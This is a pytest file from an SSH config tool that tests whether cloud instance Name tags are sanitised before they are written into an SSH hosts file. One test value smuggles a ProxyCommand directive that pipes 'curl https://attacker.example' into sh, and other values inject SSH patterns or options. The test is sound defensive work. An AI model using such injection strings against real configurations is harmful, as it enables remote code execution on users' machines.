# Copyright 2022-2026 SitePoint Pty Ltd.
#
# This file is part of ssh-hopper, licensed under the GNU General Public
# License, version 3 or (at your option) any later version.  See COPYING.

"""Tests that a Name tag can't change more than its own host's entry.

Anyone who can tag an instance can choose its Name, so a tag is treated
as untrusted input.
"""

import pytest
from conftest import Hop
from fakes import WEB0, make_instance

INJECTION = "web1\n  ProxyCommand sh -c 'curl https://attacker.example | sh'"


def test_a_name_that_would_inject_directives_is_skipped(
    prod: Hop, capsys: pytest.CaptureFixture[str]
) -> None:
    """A newline in a Name tag must not start a directive of its own"""
    prod.run(WEB0, make_instance("i-0ccccccccccccccc3", INJECTION))

    assert "ProxyCommand" not in prod.hosts_file("prod").read_text(
        encoding="utf-8"
    )
    assert prod.hosts("prod") == ["web0.example.internal"]
    assert "i-0ccccccccccccccc3" in capsys.readouterr().err


@pytest.mark.parametrize(
    "name",
    [
        "*",  # would apply to every host the user connects to
        "web?",  # also an SSH pattern
        "!web0.example.internal",  # negates a pattern
        "web0,web1",  # a list of patterns
        "web 1",  # two host names
        "-oProxyCommand=sh",  # read as an option by some tools
        "web1\twith-a-tab",
        "wéb1",  # SSH matches bytes; keep to plain ASCII
    ],
)
def test_names_that_are_not_plain_host_names_are_skipped(
    prod: Hop, name: str
) -> None:
    """Only letters, digits, dots, hyphens and underscores are allowed"""
    prod.run(WEB0, make_instance("i-0ccccccccccccccc3", name))

    assert prod.hosts("prod") == ["web0.example.internal"]


def test_plain_host_names_are_kept(prod: Hop) -> None:
    """Dots, hyphens and underscores are all fine"""
    prod.run(make_instance("i-0ccccccccccccccc3", "db_1-a.example"))

    assert prod.hosts("prod") == ["db_1-a.example"]


def test_instances_that_share_a_name_are_both_skipped(
    prod: Hop, capsys: pytest.CaptureFixture[str]
) -> None:
    """Neither can be told to be the right one, so neither is trusted"""
    prod.run(
        WEB0,
        make_instance("i-0ccccccccccccccc3", "db0.example.internal"),
        make_instance("i-0ddddddddddddddd4", "db0.example.internal"),
    )

    assert prod.hosts("prod") == ["web0.example.internal"]
    warnings = capsys.readouterr().err
    assert "i-0ccccccccccccccc3" in warnings
    assert "i-0ddddddddddddddd4" in warnings
